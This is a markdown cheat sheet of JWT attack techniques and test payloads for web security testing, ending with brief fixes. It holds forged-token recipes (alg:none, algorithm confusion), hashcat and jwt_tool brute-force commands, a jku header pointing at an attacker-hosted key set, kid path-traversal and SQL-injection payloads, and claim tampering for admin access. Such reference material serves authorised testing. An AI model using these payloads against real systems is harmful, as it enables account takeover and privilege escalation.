# JWT attacks — techniques & test payloads

A JWT is `base64url(header).base64url(payload).signature`. Decode with the built-in
**JWT Decode** convert node. Test these, in rough order of frequency:

## 1. `alg: none` (unsigned token accepted)
Use the `caido/workflows/convert/jwt-alg-none.js` convert workflow, or manually:
- Set header `{"alg":"none","typ":"JWT"}`, edit payload claims (e.g. `"role":"admin"`,
  `"sub":"admin"`), leave the signature **empty** → `header.payload.`
- Variants to try: `none`, `None`, `NONE`, `nOnE` (case filters).

## 2. Signature not verified at all
- Keep a valid structure but change the payload and **corrupt the signature** (flip a char).
- If it's still accepted, the server isn't verifying → forge anything.

## 3. Weak HMAC secret (HS256 brute force)
```bash
# jwt_tool or hashcat
hashcat -a 0 -m 16500 token.jwt wordlists/rockyou.txt
jwt_tool TOKEN -C -d wordlists/jwt-secrets.txt
```
Common weak secrets: `secret`, `password`, `changeme`, `your-256-bit-secret`, the app name.

## 4. Algorithm confusion: RS256 → HS256
If the server verifies with the **public** key but you can make it use HS256, sign your forged
token with the public key as the HMAC secret:
```bash
jwt_tool TOKEN -X k -pk public.pem     # or -X a for automatic
```
Get the public key from `/.well-known/jwks.json`, a certificate, or by deriving it from two tokens.

## 5. `jku` / `x5u` header injection (key supplied by attacker)
Point `jku` to a JWKS you host, sign with your own key:
- Header: `{"alg":"RS256","jku":"https://YOUR-OOB/jwks.json"}`
- Variants: `jku` SSRF/allow-list bypass (like open-redirect: `trusted.com@evil.com`).

## 6. `kid` injection
`kid` (key id) is often used in a file path or SQL lookup → path traversal / SQLi:
- `{"kid":"../../../../dev/null"}` then sign with empty/known key.
- `{"kid":"key' UNION SELECT 'attacker-known-secret'-- -"}`

## 7. Claim tampering (after bypassing the signature)
- Privilege: `"role":"admin"`, `"isAdmin":true`, `"scope":"admin"`
- Identity (IDOR): change `"sub"`, `"user_id"`, `"email"` to another user
- Expiry: extend `"exp"`; remove `"exp"` to test if it's enforced

## Tooling
- `jwt_tool` — https://github.com/ticarpi/jwt_tool (all of the above, automated)
- jwt.io — decode/inspect (don't paste production tokens into third-party sites)

**Fix:** pin the expected algorithm server-side; verify the signature; use strong secrets;
validate `jku`/`kid` against an allow-list; enforce `exp`/`aud`/`iss`.
